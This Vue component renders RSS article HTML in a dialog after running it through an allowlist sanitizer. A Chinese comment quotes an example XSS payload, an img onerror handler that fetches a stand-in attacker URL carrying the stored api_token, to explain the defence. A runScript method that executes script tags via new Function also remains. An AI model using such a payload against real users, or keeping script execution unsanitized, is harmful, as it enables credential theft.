<template>
  <el-dialog
    :title="rssArticleInfo.title"
    :visible.sync="show"
    :width="dialogSmallWidth"
    :fullscreen="$store.state.miniInterface"
    :class="
      isWebApp && !$store.getters.isNight ? 'status-bar-light-bg-dialog' : ''
    "
    :before-close="cancel"
  >
    <div class="rss-article-info-container" v-if="show">
      <div
        class="rss-article-content"
        ref="rssArticleContentRef"
        v-html="safeArticleHtml"
        @click="rssArticleClickHandler"
      ></div>
    </div>
  </el-dialog>
</template>

<script>
import { mapGetters } from "vuex";

export default {
  model: {
    prop: "show",
    event: "setShow"
  },
  name: "RssArticle",
  data() {
    return {
      rssArticleList: [],
      sourceUrl: "",
      sortUrls: [],
      sortName: "",
      hasMoreRssArticles: true,
      page: 1
    };
  },
  props: ["show", "rssArticleInfo"],
  computed: {
    ...mapGetters(["dialogSmallWidth", "dialogTop"]),
    rssArticleImageList() {
      return this.rssArticleList
        .filter(v => v.image)
        .map(v => this.getImage(v.image, true, true));
    },
    safeArticleHtml() {
      const raw = this.rssArticleInfo.content || this.rssArticleInfo.description;
      return this.sanitizeHtml(raw);
    }
  },
  watch: {
    show(isVisible) {
      if (isVisible) {
        this.$nextTick(this.runScript);
      }
    }
  },
  methods: {
    /*
     * RSS 正文是**第三方 feed 给的 HTML**，而且这里原本是直接 v-html。
     * 一个恶意（或被中间人改过的）订阅源只要在正文里塞
     *     <img src=x onerror="fetch('//attacker/?'+localStorage.api_token)">
     * 打开这篇文章就在应用源里执行了任意 JS，token 直接出去。
     *
     * 正文本来就该渲染 HTML（图文、链接），所以不能像书籍简介那样整体转义，
     * 只能做白名单净化：解析成 DOM，逐节点过滤。
     *   - 只保留常见排版标签，其余（script/style/iframe/object/embed/form…）整棵删除
     *   - 所有 on* 事件属性删掉
     *   - href/src 只允许 http(s) / mailto / 相对路径 / data:image
     */
    sanitizeHtml(raw) {
      const ALLOWED = new Set([
        "P","BR","DIV","SPAN","STRONG","B","EM","I","U","S","SUB","SUP",
        "H1","H2","H3","H4","H5","H6","BLOCKQUOTE","PRE","CODE",
        "UL","OL","LI","DL","DT","DD","HR",
        "TABLE","THEAD","TBODY","TFOOT","TR","TH","TD","CAPTION",
        "A","IMG","FIGURE","FIGCAPTION","SECTION","ARTICLE"
      ]);
      const doc = new DOMParser().parseFromString(
        "<body>" + String(raw == null ? "" : raw) + "</body>",
        "text/html"
      );
      const walk = (node) => {
        const children = Array.from(node.children || []);
        for (const el of children) {
          const tag = el.tagName;
          if (!ALLOWED.has(tag)) {
            el.remove();
            continue;
          }
          for (const attr of Array.from(el.attributes)) {
            const name = attr.name.toLowerCase();
            if (name.startsWith("on")) { el.removeAttribute(attr.name); continue; }
            if (name === "href" || name === "src") {
              const v = String(attr.value || "").trim();
              const ok = /^(https?:|mailto:|\/|\.|#)/i.test(v) ||
                (name === "src" && /^data:image\//i.test(v));
              if (!ok) el.removeAttribute(attr.name);
            }
            if (name === "style") {
              // 样式里也可能带 url()，保守起见整条去掉
              el.removeAttribute(attr.name);
            }
          }
          if (tag === "A") {
            el.setAttribute("rel", "noopener noreferrer");
            el.setAttribute("target", "_blank");
          }
          walk(el);
        }
      };
      walk(doc.body);
      return doc.body.innerHTML;
    },
    cancel() {
      this.$emit("setShow", false);
    },
    runScript() {
      try {
        const scriptList = this.$refs.rssArticleContentRef.querySelectorAll(
          "script"
        );
        if (scriptList.length) {
          for (let i = 0; i < scriptList.length; i++) {
            const scriptText = scriptList[i].innerText;
            new Function(scriptText)();
          }
        }
      } catch (error) {
        this.$message.error("执行脚本出错: " + error);
      }
    },
    rssArticleClickHandler(e) {
      if (
        e.target &&
        e.target.nodeName &&
        e.target.nodeName.toLowerCase() === "img"
      ) {
        const imgList = this.$refs.rssArticleContentRef.querySelectorAll("img");
        if (imgList.length) {
          const imgUrlList = [];
          let index = 0;
          for (let i = 0; i < imgList.length; i++) {
            imgUrlList.push(imgList[i].src);
            if (imgList[i] === e.target) {
              index = i;
            }
          }
          this.$store.commit("setPreviewImageIndex", index);
          this.$store.commit("setPreviewImgList", imgUrlList);
        }
      }
    }
  }
};
</script>
<style lang="stylus" scoped>
.rss-article-info-container {
  max-height: calc(var(--vh, 1vh) * 70 - 54px - 60px);
  overflow-y: auto;
}
</style>
<style lang="stylus">
.night-theme {
  .rss-article-content {
    color: var(--c-text-secondary);
  }
}
@media screen and (max-width: 750px) {
  .rss-article-info-container {
    max-height: calc(var(--vh, 1vh) * 100 - 54px - 40px) !important;
  }
}
.rss-article-info-container img {
  max-width: 100%;
}
.rss-article-info-container video {
  max-width: 100%;
}
</style>
